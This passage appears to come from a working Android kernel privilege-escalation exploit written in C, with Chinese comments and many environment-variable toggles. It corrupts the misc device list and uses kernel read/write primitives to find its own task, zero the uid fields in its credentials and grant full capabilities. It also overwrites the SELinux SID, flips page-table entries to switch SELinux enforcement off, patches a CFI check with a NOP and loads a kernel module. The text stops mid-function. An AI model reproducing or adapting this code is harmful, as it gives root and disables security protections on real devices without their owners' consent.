        long b1=syscall(SYS_sched_setattr, waiter_tid, &at, 0);
        printf("sched_setattr[BATCH n0] ret=%ld errno=%d\n",b1,errno); fflush(stdout);
      }
      memset(&at,0,sizeof at); at.size=sizeof at; at.sched_policy=0; at.sched_nice=0; errno=0;
      long sr=syscall(SYS_sched_setattr, waiter_tid, &at, 0);
      printf("sched_setattr[NORMAL n0] ret=%ld errno=%d\n",sr,errno); fflush(stdout);
    } else
    for(int i=0;i<((st==0||getenv("KS_CHAIN")||getenv("KS_READ2"))?(getenv("KS_SCHEDN")?atoi(getenv("KS_SCHEDN")):4):0) && !getenv("KS_NOSCHED");i++){   /* KS_NOSCHED/KS_SCHEDN */
      memset(&at,0,sizeof at); at.size=sizeof at; at.sched_policy=SCHED_BATCH;
      at.sched_nice=(i%2)?-5:5; errno=0;
      long sr=syscall(SYS_sched_setattr, waiter_tid, &at, 0);
      printf("sched_setattr[%d.%d] ret=%ld errno=%d\n",st,i,sr,errno); fflush(stdout);
    }
    if (st == 0 && getenv("KS_MISC1")) {
      if (!getenv("KS_FASTOPEN")) usleep(50000);
      if (!getenv("KS_BR_RF") && !getenv("KS_BR_SEQ") && !getenv("KS_FIN_MIN")) {
        g_br_hammer = 0;
        printf("BRIDGE0 hammer-stop\n"); fflush(stdout);
        { int w=0; while (!g_br_stopped && w < 2000) { usleep(1000); w++; } }
        printf("BRIDGE0 stopped=%d\n", g_br_stopped); fflush(stdout);
        usleep(10000);
      }
      if (!getenv("KS_QUIET")) { printf("BRIDGE0 open-pre\n"); fflush(stdout); }   /* v3.21: KS_QUIET 不在窗口里打印 */
      uint64_t _pr_orig = g_uhid_lnext; int _pr_or = g_uhid_lnext_ok ? 8 : -1;
      uint64_t _pst_off = getenv("KS_PSTAMP_OFF") ? strtoull(getenv("KS_PSTAMP_OFF"), 0, 0) : 0x18ULL;
      if (getenv("KS_PRESTAMP")) { g_stage2 = 1; snap_ev("g2-begin"); if (br_stamp(0, g_uhid_slot + _pst_off, 4) == 0) { if (!getenv("KS_QUIET")) { printf("BRIDGE0 prestamp ok\n"); fflush(stdout); } } else { if (!getenv("KS_QUIET")) { printf("BRIDGE0 prestamp fail\n"); fflush(stdout); } } g_stage2 = 0; snap_ev("g2-end"); }   /* v3.25: 窗口内不打印 */
      snap_ev("prestamp"); snap_func();
      if (getenv("KS_PRESTAMP") && getenv("KS_PRERESTORE") && _pr_or == 8) { int _pr_w = br_kwrite(g_uhid_slot + 0x18, &_pr_orig, 8); if (!getenv("KS_QUIET")) { printf("BRIDGE0 prerestore w=%d\n", _pr_w); fflush(stdout); } }
      snap_ev("prerestore"); snap_func();
      snap_ev("b0-pre"); snap_func(); snap_own();
      if (!getenv("KS_NO_PREOPEN_SNAP") && !getenv("KS_FASTOPEN") && br_usable()) { uint64_t _t60 = 0xdead, _t68 = 0xdead, _t70 = 0xdead; int _g2s = (int)g_stage2; g_stage2 = 1;   /* 观测不改变语义：读引发的 stamp 用 stage2 镜像(open=0) */
        int _r60 = br_kread(gw_c() + 0x30 + 0x60, &_t60, 8), _r68 = br_kread(gw_c() + 0x30 + 0x68, &_t68, 8), _r70 = br_kread(gw_c() + 0x30 + 0x70, &_t70, 8); g_stage2 = _g2s;
        { char _b[260]; int _n = snprintf(_b, sizeof _b, "PREOPEN(g2ro=1) T=%#llx T60=%#llx(r=%d) T68=%#llx(r=%d) T70=%#llx(r=%d) g2now=%d seq=%u\n", (unsigned long long)(gw_c()+0x30), (unsigned long long)_t60, _r60, (unsigned long long)_t68, _r68, (unsigned long long)_t70, _r70, (int)g_stage2, (unsigned)g_cur_stamp_seq); if (_n > 0) snap_emit(_b, (size_t)_n); } }
      if (getenv("KS_PRESTAMP2")) { g_stage2 = 1; snap_ev("g2b2-begin"); br_stamp(0, g_uhid_slot + _pst_off, 4); if (!getenv("KS_HOLD_G2")) g_stage2 = 0; snap_ev("g2b2-end"); }
      if (getenv("KS_PREOPEN_FIX")) { uint64_t _z = 0; int _pw = br_kwrite(gw_c() + 0x30 + 0x60, &_z, 8); { char _b[120]; int _n = snprintf(_b, sizeof _b, "EV preopenfix w=%d T=%#llx\n", _pw, (unsigned long long)(gw_c()+0x30)); if (_n > 0) snap_emit(_b, (size_t)_n); } }
      int fd = open(getenv("KS_ION")?"/dev/ion":"/dev/uhid", O_RDWR);
      if (getenv("KS_PRESTAMP2") && getenv("KS_HOLD_G2")) { g_stage2 = 0; snap_ev("g2b2-release"); }
      if (getenv("KS_STABLE_T") && fd >= 0) { g_br_fd = fd; o3_stabilize_t(); }
      /* v5.75 O2: FASTHEAD — restore misc_list head.next to the verified first real node
         (uhid node = 0xffffff800a610c90 + slide) immediately after the fake open.
         Do NOT touch head.prev unless verification fails; never write 0. */
      if (getenv("KS_FASTHEAD") && fd >= 0) {
        /* original head.next is NOT uhid: uhid.prev chain runs backward to ashmem..mtp_usb
           and mtp_usb.prev == head. Only head.next is corrupted; walk max 32 from uhid.prev
           to find the true first node (normally 6 steps), then restore head.next only.
           Never touch uhid.prev; never write 0. */
        uint64_t first = 0, hp = 0, hn = 0, cur = g_uhid_slot + 8, pv = 0, fpv = 0, fpre = 0, tn = 0;
        int steps = 0, w1 = 0, found = 0;
        g_br_fd = fd;
        br_kread(g_sel, &hn, 8); br_kread(g_sel + 8, &hp, 8);
        for (steps = 0; steps < 32; steps++) {
          if (!cur || ((cur >> 48) != 0xffff)) break;
          if (br_kread(cur + 8, &pv, 8) != 8) break;
          if (pv == g_sel) { first = cur; found = 1; break; }
          if (!pv || ((pv >> 48) != 0xffff) || pv == cur) break;
          cur = pv;
        }
        if (found) {
          br_kread(first, &fpre, 8); br_kread(first + 8, &fpv, 8);
          w1 = br_kwrite(g_sel, &first, 8);
          br_kread(g_sel, &hn, 8); br_kread(g_sel + 8, &hp, 8);
          br_kread(first + 8, &fpv, 8);
          if (hp && ((hp >> 48) == 0xffff) && hp != g_sel) { br_kread(hp, &tn, 8); }
        }
        { int ok = (found && w1 == 8 && hn == first && fpv == g_sel && hp && ((hp >> 48) == 0xffff) && tn == g_sel);
          printf("FINM FASTHEAD steps=%d first=%#llx head.next=%#llx head.prev=%#llx first.next=%#llx first.prev=%#llx tail.next=%#llx ok=%d\n",
                 steps, (unsigned long long)first, (unsigned long long)hn, (unsigned long long)hp,
                 (unsigned long long)fpre, (unsigned long long)fpv, (unsigned long long)tn, ok); fflush(stdout);
          if (ok) {
            g_fasthead_ok = 1;
            unsetenv("KS_UNLINKF"); unsetenv("KS_FIXLIST"); unsetenv("KS_REBUILDLIST");
            unsetenv("KS_HEAL"); unsetenv("KS_HEAL2"); unsetenv("KS_HEALHEAD");
            unsetenv("KS_MLSAVE"); unsetenv("KS_MLRESTORE_EARLY"); unsetenv("KS_MLRESTORE");
            unsetenv("KS_MLSAVE3"); unsetenv("KS_MLRESTORE3");
            if (!getenv("KS_FASTHEAD_VERIFY")) {
              unsetenv("KS_WALKORIG"); unsetenv("KS_REBUILD2");
              printf("FINM FASTHEAD skip-walk\n"); fflush(stdout);
            } else printf("FINM FASTHEAD verify-keep-walk\n"); fflush(stdout);
          }
        }
      }
      printf("BRIDGE0 open /dev/uhid fd=%d errno=%d\n", fd, errno); fflush(stdout);
      snap_ev("b0-open"); snap_own(); snap_fds("b0-open"); snap_func(); snap_misc("b0-open");
      if (getenv("KS_WATCH0")) { pthread_t _w0; if (pthread_create(&_w0, NULL, trap_watch_fn, NULL) == 0) { printf("FINM watch0 on\n"); fflush(stdout); } }
      if (getenv("KS_TRAPFAIL") && getenv("KS_POLLEARLY")) { pthread_t _te; pthread_create(&_te, NULL, trap_poll_thread, NULL); printf("FINM trap poll thread early\n"); fflush(stdout); }
      if (getenv("KS_EARLYHEAL") && fd >= 0 && !g_fasthead_ok) {   /* v3.17: heal1 提前到 open 后立刻（preload 前） */
        uint64_t h1 = getenv("KS_HEALHEAD") ? g_sel : (g_uhid_slot + 0x18); g_br_fd = fd;
        if (getenv("KS_NOVOP_EARLY")) g_vop_disabled = 1;   /* v3.23: earlyheal 不用 victimop */
        int hw = br_kwrite(getenv("KS_V3") ? (gw_c() + 0x28) : (g_W - 0x20), &h1, 8);
        printf("BRIDGE0 earlyheal w=%d h1=%#llx\n", hw, (unsigned long long)h1); fflush(stdout);
        snap_ev("earlyheal"); if (!getenv("KS_HEAL_NOSNAP")) { snap_func(); snap_own(); snap_fds("earlyheal"); } else { snap_own(); } snap_misc("earlyheal");
        g_vop_disabled = 0;
      }
      if (getenv("KS_BR_RF") && fd >= 0) {
        g_br_fd = fd;
        br_stamp(1, g_br_target, g_br_size);
        printf("BRIDGE0 rf-restamp done\n"); fflush(stdout);
      }
      if (getenv("KS_BR_SEQ") && fd >= 0) {
        g_br_fd = fd;
        if (getenv("KS_BR_BIDTEST")) {
          for (int kk = 0; kk < 3; kk++) {
            unsigned char t1[16]; memset(t1, 0, sizeof t1);
            int r1 = br_kread_bid(g_init_task + 0x7D8, t1, 16);
            printf("BIDTEST[%d] comm='%.15s' r=%d\n", kk, (char *)t1, r1); fflush(stdout);
          }
          { unsigned char t2[16]; memset(t2, 0, sizeof t2);
            int r2 = br_kread_bid(g_init_task + 0x638, t2, 16);
            printf("BIDTEST cred16=%#llx %#llx r=%d (expect cred=%#llx)\n",
                   (unsigned long long)*(uint64_t*)(t2+0), (unsigned long long)*(uint64_t*)(t2+8), r2,
                   (unsigned long long)(0xffffff800a4dbcb8ULL + g_sel_slide)); fflush(stdout); }
        }
        { uint64_t hn = 0; int n0 = br_kread(g_sel, &hn, 8);
          printf("SEQ0 misc_list.head.next=%#llx n=%d (g_sel=%#llx, F.list=%#llx)\n", (unsigned long long)hn, n0, (unsigned long long)g_sel, (unsigned long long)(g_cs_win+0x18)); fflush(stdout);
          /* ★ 找回原链表头：head.prev → 逆走 list.prev 到最后到 first（gate-safe bid8） */
          if (!getenv("KS_NO_WALK")) { uint64_t last=0, node=0, prev=0; int st2=0;
            br_bid8(g_sel + 8, &last);
            node = last; printf("SEQ0b head.prev(last)=%#llx\n", (unsigned long long)last); fflush(stdout);
            while (node && node != g_sel && st2 < 256) {
              br_bid8(node + 8, &prev);
              if (prev == g_sel) break;
              node = prev; st2++;
            }
            if (node && node != g_sel) { g_br_next = node;
              printf("SEQ0b orig-first-node=%#llx (walk %d)\n", (unsigned long long)node, st2); fflush(stdout); } } }
        { unsigned char bb[0x210]; uint64_t it = g_init_task;
          int n1 = br_kread(it + 0x638, bb, 0x200);
          printf("SEQ1 anchors n=%d cred=%#llx real=%#llx comm='%.14s'\n", n1,
                 (unsigned long long)*(uint64_t*)(bb+0), (unsigned long long)*(uint64_t*)(bb+0x1C8),
                 (char*)(bb+0x1A0)); fflush(stdout);
          { uint64_t tnext = 0; int n2 = br_kread(it + 0x508, &tnext, 8);
            uint64_t pid1 = tnext ? (tnext - 0x508ULL) : 0, p1cred = 0, tsec = 0; uint32_t sid = 0; char cm[16]; int n3=0,n4=0,n5=0,n6=0;
            printf("SEQ2 init_task.tasks.next=%#llx n=%d\n", (unsigned long long)tnext, n2); fflush(stdout);
            if (pid1) {
              n3 = br_bid_ptr(pid1 + 0x638, &p1cred);
              memset(cm,0,sizeof cm); n4 = br_kread(pid1 + 0x7D8, cm, 16);
              printf("SEQ3 pid1=%#llx cred=%#llx comm='%.15s' n=%d/%d\n", (unsigned long long)pid1,
                     (unsigned long long)p1cred, cm, n3, n4); fflush(stdout);
              if (p1cred) {
                n5 = br_bid_ptr(p1cred + 0x78, &tsec);
                printf("SEQ4 pid1.cred+0x78(tsec)=%#llx n=%d\n", (unsigned long long)tsec, n5); fflush(stdout);
                if (tsec) { uint64_t ts8 = 0; n6 = br_bid8(tsec, &ts8);
                  sid = (uint32_t)(ts8 >> 32);
                  printf("SEQ5 tsec[0:8]=%#llx osid=%u sid=%u n=%d\n", (unsigned long long)ts8, (uint32_t)ts8, sid, n6); fflush(stdout); }
                /* ★ FIN: 走 tasks 链按 comm 找本进程 task → cred → 改字段 + sid */
                if (sid && !getenv("KS_NO_FIN")) {
                  const char *tc = getenv("KS_COMM"); if (!tc) tc = "gl";
                  printf("FIN start\n"); fflush(stdout);
                  uint64_t orig_bid = g_bootid_orig_saved ? g_bootid_orig : 0;
                  if (!orig_bid) br_kread(g_bootid_data, &orig_bid, 8);
                  printf("FIN orig_bid=%#llx\n", (unsigned long long)orig_bid); fflush(stdout);
                  uint64_t node = 0;
                  if (getenv("KS_FIN_FWD")) br_kread(it + 0x508, &node, 8);
                  else { br_bid8(it + 0x510, &node); }   /* ★ 从链尾走（新进程在尾，找 "gl" 更快） */
                  printf("FIN node0=%#llx (fwd=%d)\n", (unsigned long long)node, getenv("KS_FIN_FWD") ? 1 : 0); fflush(stdout);
                  uint64_t self_task = 0; int steps = 0;
                  for (steps = 0; steps < 800 && node && node != it + 0x508; steps++) {
                    uint64_t task = node - 0x508;
                    char cm2[16]; uint64_t nx = 0;
                    memset(cm2, 0, sizeof cm2);
                    { uint64_t c8 = 0; br_bid8(task + 0x7D8, &c8); memcpy(cm2, &c8, 8); }
                    if (steps < 6) { printf("FIN step[%d] task=%#llx comm='%.12s'\n", steps, (unsigned long long)task, cm2); fflush(stdout); }
                    if (!strncmp(cm2, tc, strlen(tc))) {
                      self_task = task;
                      printf("FIN found task=%#llx comm='%s' steps=%d\n", (unsigned long long)task, cm2, steps); fflush(stdout);
                      break; }
                    if (getenv("KS_FIN_FWD")) { br_bid8(task + 0x508, &nx); }
                    else { br_bid8(node + 8, &nx); }
                    if (!nx) break; node = nx;
                    if ((steps % 50) == 49) { printf("FIN walk step=%d node=%#llx comm='%.12s'\n", steps, (unsigned long long)node, cm2); fflush(stdout); }
                  }
                  printf("FIN walk done steps=%d self=%#llx\n", steps, (unsigned long long)self_task); fflush(stdout);
                  g_self_task = self_task;
                  if (self_task && !getenv("KS_FIN_WALK")) {
                    uint64_t tc_cred = 0, tc_real = 0, tc_tsec = 0;
                    br_bid_ptr(self_task + 0x638, &tc_cred);
                            printf("FIN cred=%#llx real_cred=%#llx\n", (unsigned long long)tc_cred, (unsigned long long)tc_real); fflush(stdout);
                    if (tc_cred) {
                      unsigned char z[0x20]; memset(z, 0, sizeof z);
                      int w1 = br_kwrite(tc_cred + 0x04, z, 0x20);
                      uint64_t cp[5] = {0, 0x3fffffffffULL, 0x3fffffffffULL, 0x3fffffffffULL, 0};
                      int w2 = br_kwrite(tc_cred + 0x28, cp, 0x28);
                      int w3 = -1;
                      br_bid_ptr(tc_cred + 0x78, &tc_tsec);
                      if (tc_tsec && !getenv("KS_NOSIDW")) w3 = br_kwrite(tc_tsec + 4, &sid, 4);
                      if (orig_bid) { uint64_t ob = g_bootid_orig_saved ? g_bootid_orig : orig_bid; br_kwrite(g_bootid_data, &ob, 8); }   /* 恢复 boot_id data 指针 */
                      printf("FIN writes uid=%d caps=%d sid=%d (tsec=%#llx)\n", w1, w2, w3, (unsigned long long)tc_tsec); fflush(stdout);
                      printf("FIN getuid=%d euid=%d\n", getuid(), geteuid()); fflush(stdout); maybe_readlast();
                      { FILE *sf = fopen("/proc/self/status", "r"); char ln[256];
                        while (sf && fgets(ln, sizeof ln, sf)) {
                          if (!strncmp(ln, "Uid:", 4) || !strncmp(ln, "Gid:", 4) || !strncmp(ln, "CapEff:", 7)) {
                            printf("FIN status: %s", ln); fflush(stdout); } }
                        if (sf) fclose(sf); }
                    }
                  }
                }
              }
            }
          }
        }
      }
      if (getenv("KS_FIN_MIN") && fd >= 0) {
        g_br_fd = fd;
        if (getenv("KS_RESTORE") && g_uhid_slot) { uint64_t rv=0; br_kread(g_uhid_slot, &rv, 8); g_uhid_fops_orig = rv; printf("FINM uhid_fops orig=%#llx\n", (unsigned long long)rv); fflush(stdout); }
        if (getenv("KS_FORKT")) { int cp = fork();
          if (cp == 0) { dprintf(1, "FINM pre-fork child ok uid=%d euid=%d\n", getuid(), geteuid()); _exit(0); }
          printf("FINM pre-fork parent ret=%d\n", cp); fflush(stdout); }
        { int kfd = open("/data/local/tmp/testko.ko", O_RDONLY);
          if (kfd >= 0) { struct stat kst;
            g_ko_fd = open("/data/local/tmp/testko.ko", O_RDONLY);
            if (fstat(kfd, &kst) == 0 && kst.st_size > 0) {
              g_ko = malloc(kst.st_size);
              if (g_ko) { ssize_t kr = read(kfd, g_ko, kst.st_size);
                if (kr == (ssize_t)kst.st_size) g_ko_size = kst.st_size; else { free(g_ko); g_ko = 0; } } }
            close(kfd);
            printf("FINM preload ko=%p size=%zu\n", (void*)g_ko, g_ko_size); fflush(stdout); } }
        printf("FINM after-preload\n"); fflush(stdout);
        if (getenv("KS_INITEST") && g_ko) { errno = 0; long ir0 = syscall(SYS_init_module, g_ko, g_ko_size, "");
          printf("FINM initest ret=%ld errno=%d\n", ir0, errno); fflush(stdout); }
        if (getenv("KS_PGTEST")) {
          uint64_t g1 = 0, g2 = 0, a0 = 0, b0 = 0;
          br_bid8(0xffffff800b288000ULL + g_sel_slide, &a0);
          br_bid8(0xffffff8009d89000ULL + g_sel_slide, &b0);
          printf("FINM pgtest A(b288000)[0]=%#llx B(9d89000)[0]=%#llx\n", (unsigned long long)a0, (unsigned long long)b0); fflush(stdout);
          { int _r; for (_r=0; _r<4; _r++) {
              if (getenv("KS_TEXTREAD")) { if (br_kread(0xffffff8009d018b0ULL + g_sel_slide, &g1, 8) == 8 && g1) break; }
              else { if (br_bid_k(0xffffff8009d018b0ULL + g_sel_slide, 4, &g1) >= 0 && g1) break; }
            } if (!g1) printf("perm g1 read fail after 4 tries\n"); }
          br_bid_k(0xffffff8009d018c0ULL + g_sel_slide, 4, &g2);
          printf("FINM pgtest globals g1(9d018b0)=%#llx g2(9d018c0)=%#llx\n", (unsigned long long)g1, (unsigned long long)g2); fflush(stdout);
          { uint64_t sv = 0; br_bid8(0xffffff8009d02af8ULL + g_sel_slide, &sv);
            printf("FINM pgtest selstate@9d02af8=%#llx\n", (unsigned long long)sv); fflush(stdout); }
          { uint64_t va = 0xffffff800a4cd900ULL + g_sel_slide;
            uint64_t base = 0xffffff8009d89000ULL + g_sel_slide;
            uint64_t e0 = 0, e1 = 0, e2 = 0;
            br_bid8(base + ((va >> 30) & 0x1FF) * 8, &e0);
            printf("FINM pgwalk va=%#llx L0 idx=%llu ent=%#llx\n", (unsigned long long)va, (unsigned long long)((va >> 30) & 0x1FF), (unsigned long long)e0); fflush(stdout);
            if ((e0 & 3) == 3) {
              uint64_t t1 = (e0 & 0x0000FFFFFFFFF000ULL) + 0xffffffc000000000ULL - g1;
              br_bid8(t1 + ((va >> 21) & 0x1FF) * 8, &e1);
              printf("FINM pgwalk L1 tbl=%#llx idx=%llu ent=%#llx\n", (unsigned long long)t1, (unsigned long long)((va >> 21) & 0x1FF), (unsigned long long)e1); fflush(stdout);
              if ((e1 & 3) == 3) {
                uint64_t t2 = (e1 & 0x0000FFFFFFFFF000ULL) + 0xffffffc000000000ULL - g1;
                br_bid8(t2 + ((va >> 12) & 0x1FF) * 8, &e2);
                printf("FINM pgwalk L2 tbl=%#llx idx=%llu ent=%#llx\n", (unsigned long long)t2, (unsigned long long)((va >> 12) & 0x1FF), (unsigned long long)e2); fflush(stdout);
              }
            }
          }
          for (;;) __asm__ __volatile__("yield" ::: "memory");
        }
        /* ★★ heal 步骤1（RPC#1，先于 perm）：假的 fake.list.next -> &uhid_misc.list */
        printf("FINM heal1-enter\n"); fflush(stdout);
        /* ★ 去掉 uhid 探针的两次 br_kread（省 RPC、少耗窗口） */
        if (getenv("KS_NOHEAL1")) { printf("FINM heal1 skipped (KS_NOHEAL1)\n"); fflush(stdout); }
        else { uint64_t h1 = getenv("KS_HEALHEAD") ? g_sel : (g_uhid_slot + 0x18);   /* ★ v3.19: KS_HEALHEAD→head */
          uint64_t ht = getenv("KS_V3") ? (gw_c() + 0x28) : (g_W - 0x20);   /* v3.18: v3.0 的 F.list.next=C+0x28 */
          printf("FINM heal1 pre: cmd=%d stamp_calls=%d paused=%d hammer=%d\n", g_cs_cmd, g_stamp_calls, g_br_paused, g_br_hammer); fflush(stdout);
          int hw = br_kwrite(ht, &h1, 8);
          printf("FINM heal1 post: hw=%d cmd=%d stamp_calls=%d ht=%#llx\n", hw, g_cs_cmd, g_stamp_calls, (unsigned long long)ht); fflush(stdout);
          /* ★ 写后立刻回读（中间不放 printf/任何 syscall，减少可抢占间隙） */
          double rb1 = 0; int rbr = br_bid8(ht, (uint64_t*)&rb1);
          printf("FINM heal1: *(R=%#llx)=%#llx w=%d rb=%#llx r=%d %s\n", (unsigned long long)(g_W-0x20), (unsigned long long)h1, hw, (unsigned long long)(uint64_t)rb1, rbr, (uint64_t)rb1==h1?"OK":"MISMATCH"); fflush(stdout); }
        printf("FINM heal1-done\n"); fflush(stdout);
            /* ★ heal 步骤2/3 提前到 cred 读之前（避免桥窗耗损后才做） */
            if (getenv("KS_HEAL")) {
              uint64_t A3 = g_sel, dn3 = 0;
              /* ★ uhid.prev 链有自环（sel28 实测）；改用 head.prev（旧 heal 验证过的起点） */
              br_bid8(A3 + 8, &dn3);
              printf("FINM heal-f0: head.prev=%#llx\n", (unsigned long long)dn3); fflush(stdout);
              uint64_t cur3 = dn3;
              for (int h3 = 0; h3 < 4096; h3++) {
                uint64_t pv3 = 0, nx3b = 0;
                { unsigned char tt[16];   /* ★ 一次 16B 读：next+prev 同时取（跳数减半） */
                  if (br_kread_bid(cur3, tt, 16) >= 8) { nx3b = *(uint64_t*)tt; pv3 = *(uint64_t*)(tt+8); }
                  else br_bid8(cur3 + 8, &pv3); }
                (void)nx3b;
                if (h3 < 128) { printf("FINM heal-fw h=%d cur=%#llx pv=%#llx\n", h3, (unsigned long long)cur3, (unsigned long long)pv3); fflush(stdout); }
                if (h3 == 13) { uint64_t nx3=0; br_kread(cur3, &nx3, 8);
                  printf("FINM heal-node13 cur=%#llx next=%#llx prev=%#llx\n", (unsigned long long)cur3, (unsigned long long)nx3, (unsigned long long)pv3); fflush(stdout); }
                if (pv3 == A3) break;
                cur3 = pv3;
              }
              int hr3 = br_kwrite(A3, &cur3, 8);
              uint64_t ck3 = 0; br_bid8(A3, &ck3);
              printf("FINM heal-f0: F=%#llx w=%d head.next=%#llx\n", (unsigned long long)cur3, hr3, (unsigned long long)ck3); fflush(stdout);
            }
        printf("FINM perm-enter\n"); fflush(stdout);
        if (getenv("KS_DUMPLOG") && getenv("KS_DUMPEARLY")) dump_logbuf_via_bridge();
        if (getenv("KS_G1STAMP")) { g_g1stamp_dummy = br_stamp(0, pst_tgt(), 4); printf("G1STAMP rc=%d\n", g_g1stamp_dummy); fflush(stdout); }   /* v3.27: 验证 stamp 执行 */
        if (getenv("KS_PERM")) {
          if (getenv("KS_EARLYBR") && g_br_fd >= 0) {   /* ★ perm 前再 heal 一次（窗口压到微秒） */
            if (br_stamp(0, pst_tgt(), 4) == 0) { printf("PERM-HEAL ok\n"); fflush(stdout); } }
          uint64_t g1 = 0;
          { int _r; for (_r=0; _r<4; _r++) {
              if (getenv("KS_TEXTREAD")) { if (br_kread(0xffffff8009d018b0ULL + g_sel_slide, &g1, 8) == 8 && g1) break; }
              else { if (br_bid_k(0xffffff8009d018b0ULL + g_sel_slide, 4, &g1) >= 0 && g1) break; }
            } if (!g1) printf("perm g1 read fail after 4 tries\n"); }
          uint64_t va = 0xffffff8009d02af8ULL + g_sel_slide;
          uint64_t pte_i = 0, pte_l = 0;
          uint64_t pa_i = pgwalk_pte(va, g1, &pte_i);
          printf("FINM perm va=%#llx pa_i=%#llx pte_i=%#llx g1=%#llx\n", (unsigned long long)va, (unsigned long long)pa_i, (unsigned long long)pte_i, (unsigned long long)g1); fflush(stdout);
          if (pa_i && pte_i) {
            uint64_t ph = pte_i & 0x0000FFFFFFFFF000ULL;
            uint64_t linva = ph + 0xffffffc000000000ULL - g1;
            uint64_t pa_l = pgwalk_pte(linva, g1, &pte_l);
            printf("FINM perm linva=%#llx pa_l=%#llx pte_l=%#llx\n", (unsigned long long)linva, (unsigned long long)pa_l, (unsigned long long)pte_l); fflush(stdout);
            if (pa_l && pte_l) {
              uint64_t n1 = pte_i & ~(1ULL << 7), n2 = pte_l & ~(1ULL << 7);
              int w1 = br_kwrite(pa_i, &n1, 8), w2 = br_kwrite(pa_l, &n2, 8);
              printf("FINM perm pte un-ro w1=%d w2=%d\n", w1, w2); fflush(stdout);
              uint8_t z = 0;
              /* 只写 enforcing 字节（+1），保留 initialized=1（写 4 字节清掉 initialized 会
                 让 SELinux 变"未 load_policy" → SID/binder EINVAL → system_server 崩、UI 崩）。 */
              int w3 = getenv("KS_NOENFW") ? 0 : br_kwrite(linva + (va & 0xFFF) + 1, &z, 1);
              printf("FINM perm write enforcing(byte+1)=0 via lin -> %d\n", w3); fflush(stdout);
              { uint64_t sb = 0; int sr = br_kread(linva + (va & 0xFFF), &sb, 8);
                printf("FINM perm state bytes=%#llx r=%d (init byte3=%d)\n", (unsigned long long)sb, sr, (int)((sb >> 24) & 0xff)); fflush(stdout); }
              { int ef = open("/sys/fs/selinux/enforce", O_RDONLY); char b[8] = {0};
                if (ef >= 0) { ssize_t r = read(ef, b, 7); (void)r; close(ef); }
                printf("FINM perm enforce now='%s'\n", b); fflush(stdout); }
              if (getenv("KS_CFIPATCH")) {
                uint64_t pva = 0xffffff80081f8888ULL + g_sel_slide;
                uint64_t pte_c = 0, pte_c2 = 0;
                uint64_t pa_c = pgwalk_pte(pva, g1, &pte_c);
                if (pa_c && pte_c) {
                  uint64_t phc = pte_c & 0x0000FFFFFFFFF000ULL;
                  uint64_t linc = phc + 0xffffffc000000000ULL - g1;
                  uint64_t pa_c2 = pgwalk_pte(linc, g1, &pte_c2);
                  printf("FINM cfipatch pva=%#llx pa=%#llx pte=%#llx linc=%#llx pa2=%#llx pte2=%#llx\n", (unsigned long long)pva, (unsigned long long)pa_c, (unsigned long long)pte_c, (unsigned long long)linc, (unsigned long long)pa_c2, (unsigned long long)pte_c2); fflush(stdout);
                  if (pa_c2 && pte_c2) {
                    uint64_t nn1 = pte_c & ~(1ULL << 7), nn2 = pte_c2 & ~(1ULL << 7);
                    int q1 = br_kwrite(pa_c, &nn1, 8), q2 = br_kwrite(pa_c2, &nn2, 8);
                    printf("FINM cfipatch pte wr q1=%d q2=%d\n", q1, q2); fflush(stdout);
                    uint32_t nop = 0xd503201f;
                    int wp = br_kwrite(linc + (pva & 0xFFF), &nop, 4);
                    printf("FINM cfipatch wrote nop -> %d\n", wp); fflush(stdout);
                  }
                }
              }

              if (getenv("KS_ALIAS")) {
                uint64_t stk = 0;
                uint64_t _stask = 0;
                if (getenv("KS_ALIASIT")) { uint64_t _v = 0; int _rr2 = br_bid8(g_init_task + 0x70, &_v); printf("FINM aliasit init+0x70 rr=%d v=%#llx\n", _rr2, (unsigned long long)_v); fflush(stdout); }
                if (!getenv("KS_ALIASIT")) {
                  const char *tc = getenv("KS_COMM"); if (!tc) tc = "ghostloc";
                  for (int cpu = 0; cpu < 8 && _stask == 0; cpu++) {
                    uint64_t base = 0, rq = 0, cur = 0;
                    br_kread(0xffffff800a4227c8ULL + g_sel_slide + (uint64_t)cpu * 8, &base, 8);
                    if (!base || (base >> 48) != 0) continue;
                    rq = base + 0xffffff8009ea8c40ULL + g_sel_slide;
                    if ((rq >> 48) != 0xffff) continue;
                    if (br_kread(rq + 0xB70ULL, &cur, 8) <= 0) continue;
                    if (!cur || (cur >> 48) != 0xffff) continue;
                    char cmc[16]; memset(cmc, 0, 16);
                    uint64_t c8 = 0; br_bid8(cur + 0x7D8, &c8); memcpy(cmc, &c8, 8);
                    if (!strncmp(cmc, tc, strlen(tc))) _stask = cur;
                  }
                  printf("FINM alias rqcur self=%#llx\n", (unsigned long long)_stask); fflush(stdout);
                }
                printf("FINM alias g_self=%#llx\n", (unsigned long long)_stask); fflush(stdout);
                if (!_stask) { printf("FINM alias self=0 skip\n"); fflush(stdout); }
                else { int _rr = br_kread(_stask + 0x70, &stk, 8);
                printf("FINM alias self=%#llx rr=%d stack=%#llx\n", (unsigned long long)_stask, _rr, (unsigned long long)stk); fflush(stdout);
                  if (getenv("KS_ALIASCAN")) { for (int _o = 0; _o < 0x110; _o += 8) { uint64_t _v = 0; br_bid8(_stask + _o, &_v); printf("ALSCAN %#x=%#llx\n", _o, (unsigned long long)_v); } fflush(stdout); }
                  if (stk < 0xffffff8000000000ULL || stk >= 0xffffffc000000000ULL) { printf("FINM alias stack bad range, skip\n"); fflush(stdout); stk = 0; }
                }
                if (stk) {
                  uint64_t pvaT = 0xffffff800846180cULL + g_sel_slide;
                  uint64_t pteT = 0, paT = pgwalk_pte(pvaT, g1, &pteT);
                  uint64_t blkP = pteT & 0x0000FFFFFFFFF000ULL;
                  uint64_t pageP = blkP + ((pvaT & 0x1FFFFFULL) & ~0xFFFULL);
                  uint64_t attr = (pteT & 0xFFFULL) & ~3ULL & ~0x80ULL; attr |= 3ULL;
                  uint64_t newpte = (pageP & ~0xFFFULL) | attr;
                  printf("FINM alias text pte=%#llx blk=%#llx pageP=%#llx newpte=%#llx\n", (unsigned long long)pteT, (unsigned long long)blkP, (unsigned long long)pageP, (unsigned long long)newpte); fflush(stdout);
                  uint64_t rbase = stk & ~0x1FFFFFULL;
                  int idx0 = (int)((stk >> 12) & 0x1FF);
                  uint64_t p0 = 0, pa0 = pgwalk_pte(stk, g1, &p0);
                  printf("FINM alias stackpage pa=%#llx pte=%#llx\n", (unsigned long long)pa0, (unsigned long long)p0); fflush(stdout);
                  if (pa0 && p0) {
                    if (!getenv("KS_APATCH")) {
                    int w = br_kwrite(pa0, &newpte, 8);
                    printf("FINM alias writepte=%d\n", w); fflush(stdout);
                    uint32_t nop = 0xd503201f;
